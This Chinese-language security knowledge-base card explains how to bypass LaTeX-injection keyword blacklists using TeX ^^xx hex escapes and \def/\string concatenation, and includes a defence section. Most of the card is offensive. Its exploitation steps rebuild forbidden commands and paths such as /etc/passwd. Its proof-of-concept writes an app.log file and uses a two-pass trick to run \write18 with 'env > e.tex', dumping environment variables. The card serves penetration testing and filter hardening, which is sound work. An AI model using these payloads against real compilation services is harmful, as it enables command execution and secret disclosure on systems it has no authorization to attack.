---
id: web-generic-latex-blacklist-ascii-escape-string-concat-bypass
title: LaTeX 注入关键字黑名单绕过：^^xx 十六进制字符转义与 \def/\string 拼接重建被禁命令名和路径
type: scenario
domain: web
path: web/generic/latex
technique: latex-keyword-blacklist-ascii-escape-string-concat-bypass
tags:
- web
- latex
- injection
- waf-bypass
- encoding
- pdftex
- tokenizer
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-13'
updated: '2026-12-13'
verification:
  verified_by: V1128
  verified_at: '2026-12-13T07:14:24+08:00'
  notes: 已通读原文（0图）核对：TeX ^^xx十六进制转义与def/string两遍拼接绕过input/include/write18/immediate/app///..黑名单，与原文题解section一致，码点e/p/o/2f正确
url: /docs/web/generic/latex/web-generic-latex-blacklist-ascii-escape-string-concat-bypass/
draft: false
kb_aliases:
- TeX ^^ 转义
- ^^xx ASCII 编码绕过
- \string 拼接命令名
- LaTeX 黑名单绕过
- immediate/input 关键字拆分
- 两遍编译重建命令
---

## 一句话结论

LaTeX 编译服务若只对上传的 `.tex` 原文做关键字黑名单（如禁止 `\input`、`\include`、`\write18`、`\immediate`、`app`、`/`、`..`），可以用 TeX 词法层的 `^^xx` 十六进制转义（`^^65`=`e`、`^^70`=`p`、`^^6f`=`o`、`^^2f`=`/`）在源码里拼出被禁字符，或用 `\def` + `\string` 把命令名拆成多段再展开，从而让 `\immediate`、`app.log`、`templates/log.html` 等敏感 token 不以明文出现却仍被编译器执行。

## 原理

- **TeX 的 `^^` 记法**：pdfTeX 在读取阶段会把 `^^xy`（x、y 为十六进制数字）替换为码点 `0xXY` 的单个字符，随后才做命令与参数解析。因此 `\imm^^65diate` 等价于 `\immediate`，`a^^70p.l^^6fg` 等价于 `app.log`，`templates^^2flog.html` 等价于 `templates/log.html`，`^^2fbin^^2fsh` 等价于 `/bin/sh`——原文检查器在源码里看不到被禁子串，编译器却看到完整命令。
- **`\string` 与 `\def` 拼接**：`\string\ctrlseq` 会输出控制序列的字符形式（不执行），配合 `\def` 把 `\immediate`、`\write18`、`\input` 拆成 `\imm`+`diate`、`\write`+`18`、`\in`+`put` 等片段，再由宏展开拼回完整命令。两遍技巧：第一遍用 `\write` 把拼接结果写进辅助 `.tex`，第二遍用 `\openin`+`\read` 逐行读回并执行，避免当前遍就触发被禁关键字。
- **过滤器的结构性缺陷**：黑名单基于原始字符串匹配，而 TeX 允许同一语义有多种拼写（`^^xx`、`\string`、宏展开、注释换行、大小写/控制序列拆分），任何“先扫字符串再交给编译器”的过滤都能被绕过；此外 `/` 被禁时可尝试 `^^2f`，路径中的 `..`、`app` 等子串同理可拆。
- **为什么可组合**：绕过只解决“写得出来”，一旦 `\input`/`\openin`/`\write18` 能被执行，就分别接上已有卡片的任意文件读取与命令执行原语，形成完整危害。

## 触发条件

- 存在 LaTeX 注入点（用户可控 `.tex` 内容被 pdflatex 等编译）。
- 防护是对源码的关键字/子串黑名单，而不是禁用 shell escape、限制文件读写或白名单化命令。
- 编译器版本支持 `^^` 记法与 `\string`（pdfTeX 常规均支持）。
- 黑名单未把 `^`、`\`、`\def`、`\string`、`\write` 等元字符整体拒绝。

## 利用步骤

1. 枚举黑名单：常见被禁项为 `\input`、`\include`、`\write18`、`\immediate`、`app`、`/`、`..`、`\x` 等；逐项确认哪些字符/子串触发拦截。
2. 对命令名用 `^^xx` 转义：把 `\immediate` 写成 `\imm^^65diate`，`\input` 写成 `\in^^70ut`，并配合 `\newwrite/\openout` 等未被禁的原语继续操作。
3. 对路径与文件名用 `^^xx` 拼装：`/etc/passwd` → `^^2fetc^^2fpasswd`，`app.log` → `a^^70p.l^^6fg`，`templates/log.html` → `templates^^2flog.html`。
4. 若连 `\immediate` 整体都被按 token 级过滤，改用两遍法：`\def\imm{\string\imme}\def\diate{diate}` 拼接，再把 `\imm\diate...` 写入 `cmd.tex`，第二个 `.tex` 用 `\openin`+`\read` 读回执行。
5. 用读文件（`\openin`+\read 打印）或 `env > out.tex` 回读验证绕过成功，再衔接命令执行 / 写文件链。

## PoC

```latex
% 直接用 ^^xx 拼出 \immediate 与 app.log，绕过关键字黑名单
\imm^^65diate\newwrite\outfile
\imm^^65diate\openout\outfile=a^^70p.l^^6fg
\imm^^65diate\write\outfile{probe}
\imm^^65diate\closeout\outfile

% \def + \string 两遍重建（第一遍写脚本，第二遍读回执行）
\def\imm{\string\imme}\def\diate{diate}
\def\wwrite{\string\write\string18}
\def\inp{\string\in}\def\iput{put}
\def\args{\string{env > e.tex\string}}
\def\cmd{\string{e.tex\string}}
\newwrite\o \openout\o=cmd.tex
\write\o{\imm\diate\wwrite\args}
\write\o{\inp\iput\cmd}
\closeout\o
\newread\f \openin\f=cmd.tex
\loop\unless\ifeof\f \read\f to\line \line \repeat \closein\f
```

说明：PoC 按原文思路压缩为示意，`^^` 码点与两遍结构未在本机复跑；仅用于授权测试环境。

## 变体与关联

- 变体：`\csname imme diate\endcsname` 一类动态构造、注释/换行拆分 token、`\catcode` 改变字符类别后重拼命令，也能达到同样效果；`^^c` 单字符形式（`^^c` 表示 c 异或 0x40）是另一种拼写。
- 关联：绕过后的读文件见 [[web-generic-latex-input-read-arbitrary-file-read]]，命令执行见 [[web-generic-latex-write18-shell-escape-mpost-rce]]，写模板触发 SSTI 见 [[web-generic-latex-write-template-file-ssti-rce]]。
- 边界：若服务禁用 shell escape、设置 `openin_any/openout_any=p` 限制文件访问、或对编译做真正的命令白名单而非字符串黑名单，本绕过无后续原语可用。

## 检测与防御

- 不依赖字符串黑名单；禁用 shell escape（`shell_escape=f`）、限制 `openin_any/openout_any`，在无敏感文件、不可写应用目录的隔离环境中编译。
- 若必须允许部分 LaTeX，使用命令/环境白名单并解析 token 级结构，拒绝 `^^`、`\def`、`\string`、`\write` 等可构造 token 的原语。
- 审计侧：对所有 LaTeX 注入点测试 `^^xx` 变形与宏拼接；检查过滤发生在原文还是宏展开后。
